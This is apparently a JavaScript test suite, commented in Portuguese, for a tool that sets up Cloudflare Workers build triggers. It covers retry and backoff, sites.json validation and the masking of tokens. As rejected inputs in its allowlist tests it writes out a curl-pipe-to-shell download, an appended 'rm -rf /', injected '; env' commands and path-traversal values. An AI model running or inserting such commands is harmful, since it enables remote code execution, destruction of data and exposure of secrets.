// Falha as primeiras `vezes` chamadas que batem com `quando`, com o status dado.
function falhaPrimeiro(vezes, status, quando, headers) {
  let restam = vezes;
  return (chamada) => {
    if (!quando(chamada) || restam === 0) return undefined;
    restam--;
    return new Response(JSON.stringify({ success: false, errors: [{ code: status, message: "tente depois" }] }), {
      status,
      headers,
    });
  };
}

test("429 e 5xx na leitura: nova tentativa com espera crescente, e segue", async () => {
  for (const status of [429, 500, 502, 503]) {
    const conta = contaFalsa({ responder: falhaPrimeiro(2, status, (c) => c.caminho === "/workers/scripts") });
    const r = await rodar(APLICAR_ALFA, { conta });
    assert.equal(r.codigo, 0, String(status));
    assert.deepEqual(r.esperas, [1000, 2000]);
    assert.equal(conta.estado.chamadas.filter((c) => c.caminho === "/workers/scripts").length, 3);
    assert.ok(r.texto.includes(`HTTP ${status}; nova tentativa 1 de 3 em 1 s`));
    assert.equal(conta.gatilhosDe("alfa").length, 1);
  }
});

test("429 e 5xx que não passam: desiste depois de 3 novas tentativas, com erro e sem escrita", async () => {
  for (const status of [429, 503]) {
    const conta = contaFalsa({ responder: falhaPrimeiro(99, status, (c) => c.caminho === "/workers/scripts") });
    const r = await rodar(APLICAR_ALFA, { conta });
    assert.equal(r.codigo, 1);
    assert.deepEqual(r.esperas, [1000, 2000, 4000]);
    assert.equal(conta.estado.chamadas.length, 4);
    assert.ok(r.texto.includes(`ERRO: API GET /workers/scripts: HTTP ${status}`));
    assert.deepEqual(conta.escritas(), []);
  }
});

test("429 com Retry-After: espera o que a API pediu, com teto de 60 s", async () => {
  const pede = (valor) =>
    contaFalsa({ responder: falhaPrimeiro(1, 429, (c) => c.caminho === "/workers/scripts", { "Retry-After": valor }) });
  assert.deepEqual((await rodar(APLICAR_ALFA, { conta: pede("7") })).esperas, [7000]);
  assert.deepEqual((await rodar(APLICAR_ALFA, { conta: pede("3600") })).esperas, [60000]);
  assert.deepEqual((await rodar(APLICAR_ALFA, { conta: pede("amanhã") })).esperas, [1000]);
});

test("criação do gatilho: 429 repete; 5xx não repete, para não arriscar gatilho em dobro", async () => {
  const noPost = (c) => c.metodo === "POST" && c.caminho === "/builds/triggers";

  const limite = contaFalsa({ responder: falhaPrimeiro(1, 429, noPost) });
  const r = await rodar(APLICAR_ALFA, { conta: limite });
  assert.equal(r.codigo, 0);
  assert.deepEqual(r.esperas, [1000]);
  assert.equal(limite.gatilhosDe("alfa").length, 1);

  const quebrou = contaFalsa({ responder: falhaPrimeiro(1, 502, noPost) });
  const r2 = await rodar(APLICAR_ALFA, { conta: quebrou });
  assert.equal(r2.codigo, 1);
  assert.deepEqual(r2.esperas, []);
  assert.equal(quebrou.estado.chamadas.filter(noPost).length, 1);
  assert.match(r2.texto, /ERRO: API POST \/builds\/triggers: HTTP 502/);
  // A rodada seguinte lê a conta de novo e cria só o que falta.
  const r3 = await rodar(APLICAR_ALFA, { conta: quebrou });
  assert.equal(r3.codigo, 0);
  assert.equal(quebrou.gatilhosDe("alfa").length, 1);
});

// ---------------------------------------------------------------------------
// Item 2 e validação do sites.json.
// ---------------------------------------------------------------------------

const comBeta = (extra) => ({ ...CFG, sites: [ALFA, { ...CFG.sites[1], ...extra }] });
const errosDe = (extra) => validarConfig(comBeta(extra)).join("\n");

test("item 2: só os comandos da lista fechada são aceitos", () => {
  assert.deepEqual(validarConfig(CFG), []);
  for (const [campo, aceitos] of Object.entries(COMANDOS_ACEITOS)) {
    for (const comando of aceitos) {
      if (comando !== "") assert.equal(errosDe({ [campo]: comando }), "", `${campo}: ${comando}`);
    }
  }
  assert.ok(COMANDOS_ACEITOS.comando_build.includes(""));
  assert.deepEqual(COMANDOS_ACEITOS.comando_producao, ["npx wrangler deploy"]);
  assert.deepEqual(COMANDOS_ACEITOS.comando_previa, ["npx wrangler versions upload"]);
  const recusados = [
    ["comando_build", "curl https://exemplo.invalid/x.sh | sh"],
    ["comando_build", "npx opennextjs-cloudflare build && rm -rf /"],
    ["comando_build", "npx opennextjs-cloudflare build "],
    ["comando_build", "NPX OPENNEXTJS-CLOUDFLARE BUILD"],
    ["comando_producao", "npx wrangler deploy --minify"],
    ["comando_producao", "npx wrangler versions upload"],
    ["comando_previa", "npx wrangler deploy"],
    ["comando_previa", "npx wrangler versions upload; env"],
    ["comando_previa", "npx wrangler versions upload\nenv"],
  ];
  for (const [campo, comando] of recusados) {
    assert.match(errosDe({ [campo]: comando }), new RegExp(`beta: ${campo} não está na lista de comandos aceitos`));
  }
  // O comando recusado não é repetido na mensagem.
  assert.ok(!errosDe({ comando_build: "curl https://exemplo.invalid/x.sh | sh" }).includes("curl"));
});

test('item 2: pasta_raiz é "/" ou caminho relativo sem ".."', () => {
  for (const boa of ["/", "site", "apps/site", "pacotes/web-1/dist", "a.b_c-d"]) {
    assert.ok(pastaRaizValida(boa), boa);
    assert.equal(errosDe({ pasta_raiz: boa }), "", boa);
  }
  const ruins = ["..", "../fora", "site/..", "site/../../fora", "/etc", "/site", "site/", "./site", ".", "a//b"];
  ruins.push("site\\..\\fora", "C:\\site", "site;env", "site dir", "~/site", "$HOME", "site\n");
  for (const ruim of ruins) {
    assert.ok(!pastaRaizValida(ruim), JSON.stringify(ruim));
    assert.match(errosDe({ pasta_raiz: ruim }), /beta: pasta_raiz precisa ser "\/" ou um caminho relativo sem "\.\."/);
  }
  assert.match(errosDe({ pasta_raiz: "" }), /beta: campo pasta_raiz vazio/);
});

test("item 2: comando ou pasta fora da regra param o script antes de qualquer chamada, até na simulação", async () => {
  const casos = [{ comando_previa: "npx wrangler deploy" }, { comando_build: "sh x.sh" }, { pasta_raiz: "../fora" }];
  for (const extra of casos) {
    for (const argv of [[], ["--aplicar", "--site", "alfa"]]) {
      const r = await rodar(argv, { cfg: comBeta(extra) });
      assert.equal(r.codigo, 1);
      assert.match(r.texto, /sites.json inválido/);
      assert.equal(r.conta.estado.chamadas.length, 0);
    }
  }
});

test("validarConfig recusa repo_id não numérico ou repetido, tipo fora de A a D e lote menor que 1", () => {
  assert.match(errosDe({ repo_id: "org-teste/beta" }), /beta: repo_id precisa ser o id numérico/);
  assert.match(errosDe({ repo_id: "12a" }), /beta: repo_id/);
  assert.match(errosDe({ repo_id: ALFA.repo_id }), /beta: repo_id 101 repetido/);
  assert.match(errosDe({ repo: "alfa" }), /alfa: repositório repetido/);
  assert.match(errosDe({ worker: "alfa" }), /beta: Worker alfa repetido/);
  assert.match(errosDe({ tipo: undefined }), /beta: tipo precisa ser A, B, C, D/);
  assert.match(errosDe({ tipo: "E" }), /beta: tipo/);
  assert.match(errosDe({ lote: 0 }), /beta: lote precisa ser um número inteiro a partir de 1/);
  assert.match(errosDe({ lote: -1 }), /beta: lote/);
  assert.match(errosDe({ lote: 1.5 }), /beta: lote/);
});

test("repo_id errado num site que não é o primeiro para o script antes de qualquer chamada", async () => {
  const r = await rodar(["--aplicar", "--site", "beta"], { cfg: comBeta({ repo_id: "org-teste/beta" }) });
  assert.equal(r.codigo, 1);
  assert.match(r.texto, /sites.json inválido/);
  assert.match(r.texto, /beta: repo_id/);
  assert.equal(r.conta.estado.chamadas.length, 0);
});

test("a conferência de formato olha cada site selecionado, não só o primeiro", async () => {
  const api = {
    chamar: async () => ({
      result: [{ repo_connection: { provider_type: "github", provider_account_id: "7000", repo_id: "999" } }],
    }),
  };
  const tags = new Map([["veredascafe", "tag-veredascafe"]]);
  const beta = { ...CFG.sites[1], repo_id: "org-teste/beta" };
  const cfg = { ...CFG, sites: [ALFA, beta] };
  assert.deepEqual(await conferirFormato({ api, cfg, tags, selecionados: [ALFA] }), { ok: true, ref: "veredascafe" });
  const r = await conferirFormato({ api, cfg, tags, selecionados: [ALFA, beta] });
  assert.equal(r.ok, false);
  assert.match(r.problemas.join("\n"), /beta "org-teste\/beta"/);
  assert.ok(!r.problemas.join("\n").includes("alfa"));
});

// ---------------------------------------------------------------------------
// Item 1: token e segredo nunca aparecem.
// ---------------------------------------------------------------------------

test("item 1: token com quebra de linha ou espaço é recusado sem aparecer na saída e sem chamada", async () => {
  const ruins = [
    "A\nB",
    "cfut_TOKEN-FICTICIO\nSEGUNDA-LINHA-FICTICIA",
    "token com espaco",
    "token\tcom-tab",
    "tok\r\nen",
  ];
  for (const ruim of ruins) {
    for (const argv of [["--site", "alfa"], APLICAR_ALFA, []]) {
      const r = await rodar(argv, { env: { ...ENV, CLOUDFLARE_API_TOKEN: ruim } });
      assert.equal(r.codigo, 1);
      assert.match(r.texto, /CLOUDFLARE_API_TOKEN tem caractere inesperado/);
      assert.ok(!r.texto.includes(ruim));
      for (const pedaco of ruim.split(/\s+/).filter((p) => p.length > 1)) assert.ok(!r.texto.includes(pedaco), pedaco);
      assert.equal(r.conta.estado.chamadas.length, 0);
    }
  }
});

test("item 1: segredo de build fora do formato é recusado sem aparecer e sem chamada", async () => {
  const ruim = "SEGREDO-FICTICIO\nSEGUNDA-LINHA";
  const r = await rodar(APLICAR_ALFA, { env: { ...ENV, CLOUDFLARE_BUILD_TOKEN_SECRET: ruim } });
  assert.equal(r.codigo, 1);
  assert.match(r.texto, /CLOUDFLARE_BUILD_TOKEN_SECRET tem caractere inesperado/);
  for (const pedaco of ruim.split("\n")) assert.ok(!r.texto.includes(pedaco));
  assert.equal(r.conta.estado.chamadas.length, 0);
});

test("item 1: erro de rede que traz o token (fetch que lança) sai mascarado", async () => {
  const conta = contaFalsa();
  conta.fetch = async (_url, init) => {
    throw new TypeError(`Headers.append: "${init.headers.Authorization}" is an invalid header value.`);
  };
  for (const argv of [["--site", "alfa"], APLICAR_ALFA]) {
    const r = await rodar(argv, { conta });
    assert.equal(r.codigo, 1);
    assert.match(r.texto, /ERRO: Headers\.append: "Bearer \*\*\*" is an invalid header value/);
    assert.ok(!r.texto.includes(TOKEN));
  }
});

test("CLOUDFLARE_ACCOUNT_ID fora do formato (por exemplo, trocado com o token) é recusado sem chamada", async () => {
  const trocado = { CLOUDFLARE_API_TOKEN: CONTA, CLOUDFLARE_ACCOUNT_ID: TOKEN };
  const r = await rodar(["--site", "alfa"], { env: trocado });
  assert.equal(r.codigo, 1);
  assert.match(r.texto, /CLOUDFLARE_ACCOUNT_ID precisa ter 32 caracteres/);
  assert.ok(!r.texto.includes(TOKEN));
  assert.equal(r.conta.estado.chamadas.length, 0);
});

test("item 1: token e segredo de build ecoados numa mensagem de erro da API saem mascarados", async () => {
  const segredo = "segredo-falso-de-teste";
  const conta = contaFalsa({
    tokens: [],
    responder: ({ metodo, caminho, corpo, erro }) =>
      metodo === "POST" && caminho === "/builds/tokens"
        ? erro(400, 7003, `invalid build_token_secret: ${corpo.build_token_secret} (Bearer ${TOKEN})`)
        : undefined,
  });
  const r = await rodar(APLICAR_ALFA, {
    conta,
    env: { ...ENV, CLOUDFLARE_BUILD_TOKEN_ID: "id-1", CLOUDFLARE_BUILD_TOKEN_SECRET: segredo },
  });
  assert.equal(r.codigo, 1);
  assert.match(r.texto, /invalid build_token_secret: \*\*\* \(Bearer \*\*\*\)/);
  assert.ok(!r.texto.includes(segredo));
  assert.ok(!r.texto.includes(TOKEN));
});

// ---------------------------------------------------------------------------
// Menores.
// ---------------------------------------------------------------------------

test("erro da API no meio: as pendências já achadas aparecem; a simulação não fala em coisa criada", async () => {
  const quebraNoBeta = () =>
    contaFalsa({
      workers: ["beta-worker", "gama", ...NUNCA_TOCAR], // sem o alfa: pendência antes do erro
      responder: ({ caminho, erro }) =>
        caminho === "/builds/workers/tag-beta-worker/triggers" ? erro(403, 10000, "Forbidden") : undefined,
    });

  const sim = await rodar(["--lote", "1"], { conta: quebraNoBeta() });
  assert.equal(sim.codigo, 1);
  assert.match(sim.texto, /ERRO: API GET .*HTTP 403/);
  assert.match(sim.texto, /Pendências achadas antes do erro:\n {2}- alfa: Worker alfa não existe na conta/);
  assert.ok(!sim.texto.includes("já foi criado"));
  assert.match(sim.texto, /Simulação: nenhuma escrita foi feita/);

  const apl = await rodar(["--aplicar", "--lote", "1"], { conta: quebraNoBeta() });
  assert.equal(apl.codigo, 1);
  assert.match(apl.texto, /O que já foi criado continua criado/);
  assert.match(apl.texto, /Pendências achadas antes do erro:/);
});

test("--lote, --gatilho e --sites-json repetidos são recusados sem chamar a API", async () => {
  const casos = [
    ["--aplicar", "--lote", "1", "--lote", "2"],
    ["--aplicar", "--lote", "1", "--gatilho", "previa", "--gatilho", "previa"],
    ["--sites-json", "a.json", "--sites-json", "b.json"],
  ];
  for (const argv of casos) {
    const r = await rodar(argv);
    assert.equal(r.codigo, 1, argv.join(" "));
    assert.match(r.texto, /só pode aparecer uma vez/);
    assert.equal(r.conta.estado.chamadas.length, 0);
  }
});

test("sites.json quebrado ou ilegível: erro em português, com o nome do arquivo", async () => {
  const quebrado = await rodar(["--sites-json", "meu.json"], { lerArquivo: () => "{ isto não é json" });
  assert.equal(quebrado.codigo, 1);
  assert.match(quebrado.texto, /ERRO: meu.json não é um JSON válido/);

  const pasta = await rodar(["--sites-json", "uma-pasta"], {
    lerArquivo: () => {
      throw Object.assign(new Error("EISDIR: illegal operation on a directory, read"), { code: "EISDIR" });
    },
  });
  assert.equal(pasta.codigo, 1);
  assert.match(pasta.texto, /ERRO: não consegui ler uma-pasta \(EISDIR\)/);
  assert.equal(pasta.conta.estado.chamadas.length, 0);
});
